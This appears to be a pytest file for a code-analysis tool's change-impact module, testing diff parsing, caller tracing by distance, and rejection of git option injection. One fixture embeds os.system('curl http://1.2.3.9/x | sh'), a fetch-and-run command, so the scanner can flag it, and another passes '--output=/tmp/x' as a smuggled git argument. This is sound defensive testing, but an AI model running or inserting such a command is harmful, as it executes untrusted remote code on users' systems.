"""Change impact: diff parsing, changed places and the callers that depend on them."""

import subprocess

from understanding import impact as im
from understanding.adapters.base import SourceFile
from understanding.analyze import analyze
from understanding.ingest.limits import Snapshot

APP = (
    "def low(x):\n"  # 1
    "    return x + 1\n"  # 2
    "\n"  # 3
    "def mid(x):\n"  # 4
    "    return low(x) * 2\n"  # 5
    "\n"  # 6
    "def top():\n"  # 7
    "    return mid(3)\n"  # 8
    "\n"  # 9
    "def alone():\n"  # 10
    "    return 0\n"  # 11
)


def _data(files: dict[str, str]) -> dict:
    snap = Snapshot(repo="t", commit_sha="x")
    snap.files = [SourceFile(path=p, content=c.encode(), commit_sha="x") for p, c in files.items()]
    return analyze(snap).to_dict()


DIFF = """diff --git a/pkg/app.py b/pkg/app.py
index 1..2 100644
--- a/pkg/app.py
+++ b/pkg/app.py
@@ -1,3 +1,3 @@
 def low(x):
-    return x
+    return x + 1
 
diff --git a/docs/notes.md b/docs/notes.md
new file mode 100644
--- /dev/null
+++ b/docs/notes.md
@@ -0,0 +1,2 @@
+-- not a header
+text
"""


def test_parse_diff_lines_and_status():
    files = im.parse_diff(DIFF)
    assert [(f.path, f.status) for f in files] == [
        ("pkg/app.py", "modified"),
        ("docs/notes.md", "added"),
    ]
    assert files[0].lines == {2} and files[0].added == 1 and files[0].removed == 1
    assert files[1].lines == {1, 2}  # a "+-- ..." line stays content, not a header


def test_change_reaches_callers_by_distance():
    data = _data({"pkg/__init__.py": "", "pkg/app.py": APP})
    r = im.compute(data, DIFF)
    assert [c["node"] for c in r["changed"]] == ["pkg.app:low"]
    got = {a["node"]: (a["distance"], a["via"]) for a in r["affected"]}
    assert got == {"pkg.app:mid": (1, "pkg.app:low"), "pkg.app:top": (2, "pkg.app:mid")}
    assert "pkg.app:alone" not in got
    notes = next(f for f in r["files"] if f["path"] == "docs/notes.md")
    assert notes["analysed"] is False


def test_paths_match_an_analysis_of_a_subfolder():
    # an analysis of repo/src names files without the src/ prefix
    data = _data({"pkg/__init__.py": "", "pkg/app.py": APP})
    r = im.compute(data, DIFF.replace("a/pkg/", "a/src/pkg/").replace("b/pkg/", "b/src/pkg/"))
    assert [c["node"] for c in r["changed"]] == ["pkg.app:low"]


def test_removed_lines_pin_to_the_line_now_there():
    diff = (
        "--- a/pkg/app.py\n+++ b/pkg/app.py\n@@ -10,3 +10,2 @@\n def alone():\n"
        "-    x = 1\n     return 0\n"
    )
    data = _data({"pkg/__init__.py": "", "pkg/app.py": APP})
    r = im.compute(data, diff)
    assert [c["node"] for c in r["changed"]] == ["pkg.app:alone"]


def test_git_range_rejects_options(tmp_path):
    import pytest

    with pytest.raises(ValueError):
        im.diff_from_git(tmp_path, "--output=/tmp/x")


def test_git_range_reads_history(tmp_path):
    def git(*a):
        cmd = ["git", "-C", str(tmp_path), *a]
        subprocess.run(cmd, check=True, capture_output=True)  # noqa: S603

    git("init", "-q")
    git("config", "user.email", "t@example.com")
    git("config", "user.name", "t")
    (tmp_path / "a.py").write_text("def f():\n    return 1\n")
    git("add", ".")
    git("commit", "-qm", "one")
    (tmp_path / "a.py").write_text("def f():\n    return 2\n")
    git("commit", "-qam", "two")
    diff = im.diff_from_git(tmp_path, "HEAD~1..HEAD")
    files = im.parse_diff(diff)
    assert files[0].path == "a.py" and files[0].lines == {2}


def test_findings_on_changed_lines_are_listed():
    src = "import os\n\ndef run(cmd):\n    os.system('curl http://1.2.3.9/x | sh')\n"
    data = _data({"pkg/__init__.py": "", "pkg/run.py": src})
    diff = (
        "--- a/pkg/run.py\n+++ b/pkg/run.py\n@@ -4,1 +4,1 @@\n-    pass\n"
        "+    os.system('curl http://1.2.3.9/x | sh')\n"
    )
    r = im.compute(data, diff)
    assert r["findings"], data["findings"]
    assert all(data["findings"][i]["evidence"][0]["line"] == 4 for i in r["findings"])
